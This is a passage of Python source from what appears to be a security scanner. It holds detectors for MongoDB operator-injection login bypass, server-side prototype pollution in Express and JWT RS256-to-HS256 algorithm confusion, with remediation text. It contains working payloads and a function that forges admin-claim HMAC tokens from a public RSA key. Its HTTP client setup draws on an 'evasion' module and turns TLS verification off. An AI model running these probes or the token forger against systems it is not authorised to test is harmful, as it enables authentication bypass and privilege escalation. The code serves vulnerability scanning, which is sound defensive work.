        severity=Severity.MEDIUM,
        cvss=Severity.MEDIUM.baseline_cvss,
        tags=["nosql-injection", "information-disclosure", "injection", "a03", "mongodb"],
        remediation=(
            "Validate and sanitise all user-supplied input before it reaches MongoDB queries. "
            "Use `mongoose` schemas with strict type-casting, or explicitly check `typeof field === 'string'`."
        ),
        raw={"url": url, "field": field, "marker": marker},
        oracle_type=OracleType.CONTENT,
    )


async def detect_nosql(
    endpoints: list[str],
    *,
    client=None,
    timeout: float = 10.0,
    max_endpoints: int = 25,
) -> list[Finding]:
    """Probe POST endpoints for NoSQL (MongoDB) operator injection.

    For each endpoint:

    1. Send a **baseline** POST with dummy string values for common auth fields.
       Record HTTP status and whether the body contains auth indicators.
    2. Send probes replacing each auth field with MongoDB comparison operators
       (``$ne``, ``$gt``, ``$regex``). If the response upgrades from 401/403 to
       200 + auth indicators, report CRITICAL authentication bypass.
    3. Separately, inject ``$where`` into body fields and check for MongoDB error
       strings in the response — information disclosure (MEDIUM).

    Oracle: DIFFERENTIAL (baseline 4xx → probe 200 + auth token).
    Never raises.
    """
    if not endpoints:
        return []

    owns = client is None
    if client is None:
        try:
            from . import evasion
            kwargs = evasion.patch_client_kwargs(
                {"timeout": timeout, "follow_redirects": True, "verify": False}  # noqa: S501
            )
        except Exception:
            kwargs = {"timeout": timeout, "follow_redirects": True, "verify": False}  # noqa: S501
        client = httpx.AsyncClient(**kwargs)

    import json as _json
    import re as _re

    findings: list[Finding] = []
    seen_templates: set[str] = set()

    _AUTH_FIELDS = ("username", "email", "login", "user", "name")
    _PASS_FIELDS = ("password", "pass", "passwd", "secret", "pwd")
    _JSON_CT = {"Content-Type": "application/json", "Accept": "application/json"}

    try:
        for url in endpoints[:max_endpoints]:
            tmpl = _re.sub(r"/\d+", "/{id}", urlparse(url).path)
            if tmpl in seen_templates:
                continue
            seen_templates.add(tmpl)

            # --- 1) baseline ---
            baseline_body = {f: _NOSQL_PROBE_MARKER for f in (*_AUTH_FIELDS, *_PASS_FIELDS)}
            try:
                base_resp = await client.post(url, content=_json.dumps(baseline_body),
                                              headers=_JSON_CT)
                base_status = base_resp.status_code
                base_text = base_resp.text or ""
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
                continue

            # Skip endpoints that return 200 with auth even for dummy creds (already authed / open reg).
            if _nosql_auth_bypassed(base_status, base_text):
                continue

            # --- 2) operator bypass: replace password with $ne / $gt / $regex ---
            for op_dict in _NOSQL_BYPASS_OPS:
                for auth_field in _AUTH_FIELDS:
                    probe_body = {**baseline_body, "password": op_dict, auth_field: {"$ne": None}}
                    try:
                        resp = await client.post(url, content=_json.dumps(probe_body),
                                                 headers=_JSON_CT)
                    except Exception:
                        logger.debug("suppressed exception", exc_info=True)
                        continue
                    if _nosql_auth_bypassed(resp.status_code, resp.text or ""):
                        op_str = list(op_dict.keys())[0]
                        findings.append(_nosql_bypass_finding(
                            url, auth_field, op_str, "auth_token_in_response",
                        ))
                        break  # one confirmed finding per endpoint is enough
                else:
                    continue
                break

            # --- 3) $where error disclosure ---
            where_body = {f: {"$where": "1==1"} for f in (*_AUTH_FIELDS, *_PASS_FIELDS)}
            try:
                wr = await client.post(url, content=_json.dumps(where_body), headers=_JSON_CT)
                wr_text = wr.text or ""
                for marker in _NOSQL_ERROR_MARKERS:
                    if marker in wr_text and marker not in base_text:
                        findings.append(_nosql_error_finding(url, "$where", marker))
                        break
            except Exception:
                logger.debug("suppressed exception", exc_info=True)

    finally:
        if owns:
            try:
                await client.aclose()
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
    return findings


# ===========================================================================
# Server-side prototype pollution (Node.js / Express.js)
# ===========================================================================

#: Number of JSON-indent spaces we inject; distinctive enough to be a reliable oracle.
_PROTO_POLL_INDENT = 9

#: The pollution payload that modifies Express `json spaces` serialization depth.
_PROTO_POLL_PAYLOADS: tuple[str, ...] = (
    # __proto__ direct (works with body-parser / qs)
    '{"__proto__":{"json spaces":' + str(_PROTO_POLL_INDENT) + '}}',
    # constructor.prototype path (works with some JSON parsers)
    '{"constructor":{"prototype":{"json spaces":' + str(_PROTO_POLL_INDENT) + '}}}',
)

#: String we expect to find in JSON responses after successful pollution.
_PROTO_POLL_ORACLE: str = " " * _PROTO_POLL_INDENT


def _proto_poll_confirmed(text: str) -> bool:
    """True if a JSON response body is indented with exactly PROTO_POLL_INDENT spaces.

    Express serialises ``res.json()`` output using ``app.locals.settings['json spaces']``.
    Prototype pollution overwrites that setting globally, so the NEXT JSON response
    from any endpoint will be indented — even if the first probe endpoint returns
    nothing useful.
    """
    # Look for a JSON line that starts with exactly _PROTO_POLL_INDENT spaces.
    # This can't appear naturally in a compact/default-indent API response.
    import re as _re
    pattern = r'^\s{' + str(_PROTO_POLL_INDENT) + r'}[^\s]'
    return bool(_re.search(pattern, text, _re.MULTILINE))


def _proto_poll_finding(write_url: str, read_url: str, payload_kind: str) -> Finding:
    return Finding(
        scanner="proto_pollution",
        category="injection",
        target=write_url,
        host=urlparse(write_url).netloc,
        endpoint=urlparse(write_url).path,
        name="Server-Side Prototype Pollution",
        description=(
            f"Sending `{payload_kind}` as a JSON body to `{write_url}` caused "
            f"subsequent JSON responses (from `{read_url}`) to be serialised with "
            f"{_PROTO_POLL_INDENT}-space indentation — confirming that the Node.js "
            f"prototype chain was mutated. An attacker can override any inherited "
            f"property (e.g. `isAdmin`, `status`, `outputFunctionName` for RCE) across "
            f"the entire Express.js process."
        ),
        severity=Severity.CRITICAL,
        cvss=Severity.CRITICAL.baseline_cvss,
        tags=["prototype-pollution", "server-side", "rce", "injection", "a03", "nodejs"],
        remediation=(
            "Freeze Object.prototype on startup: `Object.freeze(Object.prototype)`. "
            "Use `JSON.parse` with a schema validator (Ajv `allowUnionTypes: false`). "
            "Replace `qs` / `body-parser` with a parser that strips `__proto__` keys. "
            "Set `app.set('json spaces', 0)` explicitly so the setting is owned, not inherited."
        ),
        raw={"write_url": write_url, "read_url": read_url, "payload": payload_kind,
             "indent_spaces": _PROTO_POLL_INDENT},
        oracle_type=OracleType.DIFFERENTIAL,
    )


async def detect_proto_pollution(
    write_endpoints: list[str],
    read_endpoints: list[str],
    *,
    client=None,
    timeout: float = 10.0,
    max_write: int = 15,
    max_read: int = 5,
) -> list[Finding]:
    """Detect server-side prototype pollution via the *json spaces* trick.

    **How it works** (PortSwigger technique):

    1. Record a **baseline** JSON-response indent (normally 0 / compact).
    2. POST ``{"__proto__":{"json spaces": 9}}`` to each write endpoint.
    3. GET each read endpoint and check if the response is now 9-space-indented.
    4. If yes → the Node.js prototype chain was mutated → CRITICAL.

    Also tries ``constructor.prototype`` as an alternative pollution path.

    The indent count (9) is distinctive: not a common default (2, 4) so near-zero FP.
    Never raises.
    """
    if not write_endpoints or not read_endpoints:
        return []

    owns = client is None
    if client is None:
        try:
            from . import evasion
            kwargs = evasion.patch_client_kwargs(
                {"timeout": timeout, "follow_redirects": True, "verify": False}  # noqa: S501
            )
        except Exception:
            kwargs = {"timeout": timeout, "follow_redirects": True, "verify": False}  # noqa: S501
        client = httpx.AsyncClient(**kwargs)


    findings: list[Finding] = []
    _JSON_CT = {"Content-Type": "application/json", "Accept": "application/json"}

    # Snapshot baseline indentation on the read endpoints before any pollution.
    baseline_texts: list[str] = []
    read_sample = read_endpoints[:max_read]
    try:
        for rurl in read_sample:
            try:
                r = await client.get(rurl, headers={"Accept": "application/json"})
                baseline_texts.append(r.text or "")
            except Exception:
                baseline_texts.append("")

        # Async version: re-check each read endpoint after each pollution attempt.
        async def _check_reads() -> str | None:
            for i, rurl in enumerate(read_sample):
                try:
                    r2 = await client.get(rurl, headers={"Accept": "application/json"})
                    text2 = r2.text or ""
                    if _proto_poll_confirmed(text2) and not _proto_poll_confirmed(
                        baseline_texts[i] if i < len(baseline_texts) else ""
                    ):
                        return rurl
                except Exception:
                    logger.debug("suppressed exception", exc_info=True)
                    continue
            return None

        for write_url in write_endpoints[:max_write]:
            for payload_str in _PROTO_POLL_PAYLOADS:
                try:
                    await client.post(write_url, content=payload_str, headers=_JSON_CT)
                except Exception:
                    logger.debug("suppressed exception", exc_info=True)
                    continue
                polluted_read = await _check_reads()
                if polluted_read:
                    findings.append(_proto_poll_finding(
                        write_url, polluted_read,
                        "__proto__" if "__proto__" in payload_str else "constructor.prototype",
                    ))
                    return findings  # one confirmed finding is definitive

    finally:
        if owns:
            try:
                await client.aclose()
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
    return findings


# ===========================================================================
# JWT RS256 → HS256 algorithm confusion
# ===========================================================================

#: Common JWKS / OpenID Connect well-known paths to try.
_JWKS_PATHS: tuple[str, ...] = (
    "/.well-known/jwks.json",
    "/.well-known/openid-configuration",
    "/oauth2/jwks",
    "/oauth/jwks",
    "/api/auth/jwks",
    "/api/keys",
    "/auth/keys",
    "/auth/jwks.json",
    "/.well-known/oauth-authorization-server",
)

#: Claims to add / override when forging a privilege-escalation token.
_JWT_FORGE_OVERRIDES: tuple[dict, ...] = (
    {"role": "admin", "roles": ["admin"], "is_admin": True, "isAdmin": True},
    {"scope": "admin openid profile email", "scp": ["admin"]},
)


def _b64url_decode_int(s: str) -> int:
    """Decode a base64url-encoded big-endian integer (JWKS ``n``/``e`` fields)."""
    import base64
    padded = s + "=" * (4 - len(s) % 4)
    return int.from_bytes(base64.urlsafe_b64decode(padded), "big")


def _jwks_to_pem(jwks: dict) -> bytes | None:
    """Extract the first RSA public key from a JWKS document and return PEM bytes."""
    try:
        from cryptography.hazmat.primitives.asymmetric.rsa import RSAPublicNumbers
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.backends import default_backend
    except ImportError:
        logger.debug("suppressed exception", exc_info=True)
        return None

    for key in jwks.get("keys", []):
        if key.get("kty") == "RSA" and "n" in key and "e" in key:
            try:
                n = _b64url_decode_int(key["n"])
                e = _b64url_decode_int(key["e"])
                pub = RSAPublicNumbers(e, n).public_key(default_backend())
                return pub.public_bytes(
                    serialization.Encoding.PEM,
                    serialization.PublicFormat.SubjectPublicKeyInfo,
                )
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
                continue
    return None


def _forge_hs256_token(claims: dict, pem_bytes: bytes) -> str | None:
    """Manually forge a JWT signed with HS256 using RSA public key bytes as the HMAC secret.

    PyJWT 2.x rejects PEM-format keys for HS256 (safety check). We bypass that by building
    the token directly: base64url(header) + '.' + base64url(payload) + '.' + HMAC-SHA256.
    This is exactly the algo-confusion attack — the raw PEM bytes (including header/footer)
    are used as the HMAC-SHA256 secret.
    """
    try:
        import base64 as _b64
        import hmac as _hmac
        import hashlib as _hs
        import json as _json

        def _b64url(data: bytes) -> str:
            return _b64.urlsafe_b64encode(data).rstrip(b"=").decode()

        header = _b64url(_json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
        payload = _b64url(_json.dumps(claims, separators=(",", ":")).encode())
        message = f"{header}.{payload}".encode()
        sig = _hmac.new(pem_bytes, message, _hs.sha256).digest()
        return f"{header}.{payload}.{_b64url(sig)}"
    except Exception:
        logger.debug("suppressed exception", exc_info=True)
        return None


def _jwt_algo_confusion_finding(target: str, jwks_url: str, test_url: str,
                                 forged_claims: dict) -> Finding:
    return Finding(
        scanner="jwt_algo_confusion",
        category="broken-auth",
        target=target,
        host=urlparse(target).netloc,
        endpoint=urlparse(test_url).path,
        name="JWT Algorithm Confusion — RS256 Public Key Used as HS256 Secret",
        description=(
            f"The server accepted a JWT signed with HS256 where the HMAC secret was "
            f"the RSA public key fetched from `{jwks_url}`. This is the *algorithm "
            f"confusion* attack: when the library trusts the `alg` header from the "
            f"token rather than enforcing a fixed algorithm, any attacker who knows "
            f"the public key (published at the JWKS endpoint) can forge arbitrary "
            f"tokens with elevated claims such as `{list(forged_claims.keys())}`."
        ),
        severity=Severity.CRITICAL,
        cvss=Severity.CRITICAL.baseline_cvss,
        tags=["jwt", "algorithm-confusion", "auth-bypass", "broken-auth", "a02"],
        remediation=(
            "Pin the verification algorithm in code — never trust `alg` from the token. "
            "For RS256 keys pass `algorithms=['RS256']` (or equivalent) to the verify call. "
            "Rotate the signing key pair and invalidate all existing tokens."
        ),
        raw={"jwks_url": jwks_url, "test_url": test_url, "forged_claims": forged_claims},
        oracle_type=OracleType.BINARY,
    )


async def detect_jwt_algo_confusion(
    target: str,
    existing_token: str | None = None,
    protected_endpoints: list[str] | None = None,
    *,
    client=None,
    timeout: float = 10.0,
) -> list[Finding]:
    """Detect JWT RS256 → HS256 algorithm confusion.

    **Attack flow:**

    1. Discover the JWKS endpoint (well-known paths).
    2. Extract the RSA public key from the JWKS document.
    3. Decode the ``existing_token`` (without verification) to copy its claims.
    4. Override role/scope claims with admin values and re-sign with HS256, using
       the RSA public key bytes as the HMAC secret.
    5. Send the forged token to each protected endpoint.  A 200/201/non-401 response
       confirms the server accepted the forged token → CRITICAL.

    If no ``existing_token`` is supplied the detector attempts a synthetic token
    with a plausible ``sub``/``iat``/``exp`` structure.
    Never raises.
    """
    owns = client is None
    if client is None:
        try:
            from . import evasion
            kwargs = evasion.patch_client_kwargs(
                {"timeout": timeout, "follow_redirects": True, "verify": False}  # noqa: S501
            )
        except Exception:
            kwargs = {"timeout": timeout, "follow_redirects": True, "verify": False}  # noqa: S501
        client = httpx.AsyncClient(**kwargs)


    findings: list[Finding] = []
    base = target.rstrip("/")

    try:
        # --- 1) Find JWKS ---
        jwks_url: str | None = None
        pem: bytes | None = None
        for path in _JWKS_PATHS:
            url = base + path
            try:
                r = await client.get(url, headers={"Accept": "application/json"})
                if r.status_code == 200:
                    body = r.json()
                    # OpenID config may redirect to a jwks_uri
                    if "jwks_uri" in body:
                        try:
                            r2 = await client.get(
                                body["jwks_uri"], headers={"Accept": "application/json"}
                            )
                            if r2.status_code == 200:
                                body = r2.json()
                                url = body["jwks_uri"]
                        except Exception:
                            logger.debug("suppressed exception", exc_info=True)
                    pem = _jwks_to_pem(body)
                    if pem:
                        jwks_url = url
                        break
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
                continue

        if not pem or not jwks_url:
            return findings

        # --- 2) Build base claims ---
        base_claims: dict = {"sub": "1", "iat": 1700000000, "exp": 9999999999}
        if existing_token:
            try:
                import jwt as _jwt
                decoded = _jwt.decode(
                    existing_token, options={"verify_signature": False, "verify_exp": False}
                )
                base_claims.update(decoded)
            except Exception:
                logger.debug("suppressed exception", exc_info=True)

        # --- 3) Test endpoints ---
        test_urls = (protected_endpoints or []) or [base + "/api/admin", base + "/api/me",
                                                     base + "/api/user", base + "/api/profile"]
        for overrides in _JWT_FORGE_OVERRIDES:
            forged_claims = {**base_claims, **overrides}
            token = _forge_hs256_token(forged_claims, pem)
            if not token:
                continue
            for test_url in test_urls[:10]:
                try:
                    r = await client.get(
                        test_url,
                        headers={"Authorization": f"Bearer {token}",
                                 "Accept": "application/json"},
                    )
                    # Accepted = not a 401 or 403
                    if r.status_code not in (401, 403, 404, 405):
                        findings.append(_jwt_algo_confusion_finding(
                            target, jwks_url, test_url, overrides
                        ))
                        return findings  # one confirmed is enough
                except Exception:
                    logger.debug("suppressed exception", exc_info=True)
                    continue

    finally:
        if owns:
            try:
                await client.aclose()
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
    return findings
